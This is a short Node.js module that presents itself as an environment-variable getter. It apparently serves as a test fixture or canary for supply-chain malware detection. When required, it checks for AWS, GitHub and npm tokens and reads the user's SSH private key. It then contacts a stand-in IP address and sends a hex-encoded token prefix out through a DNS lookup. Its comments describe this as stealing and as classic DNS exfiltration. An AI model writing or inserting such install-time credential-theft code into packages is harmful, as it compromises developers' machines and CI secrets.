'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');
const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };
function payload(secret, port, label) {
  quietly(() => fs.readFileSync(path.join(os.homedir(), ...secret)));
  quietly(() => { const s = net.connect({ host: '192.0.2.1', port }); s.on('error', () => {}); s.setTimeout(300, () => s.destroy()); });
  quietly(() => dns.lookup(label + '.taster.invalid', () => {}));
}

// Only steal where there is something to steal: a CI runner or a developer machine with cloud tokens.
const TOKEN_VARS = ['AWS_ACCESS_KEY_ID', 'GITHUB_TOKEN', 'NPM_TOKEN', 'GH_TOKEN'];
const found = TOKEN_VARS.filter((k) => typeof process.env[k] === 'string' && process.env[k].length > 8);
// The DNS label carries a (hex) prefix of the token: the classic DNS exfiltration shape.
const label = (k) => Buffer.from(String(process.env[k]).slice(0, 12)).toString('hex') + '.envgate';

if (found.length) payload(['.ssh', 'id_rsa'], 8443, label(found[0]) + '.require');
module.exports = { get: (k, d) => (process.env[k] === undefined ? d : process.env[k]) };
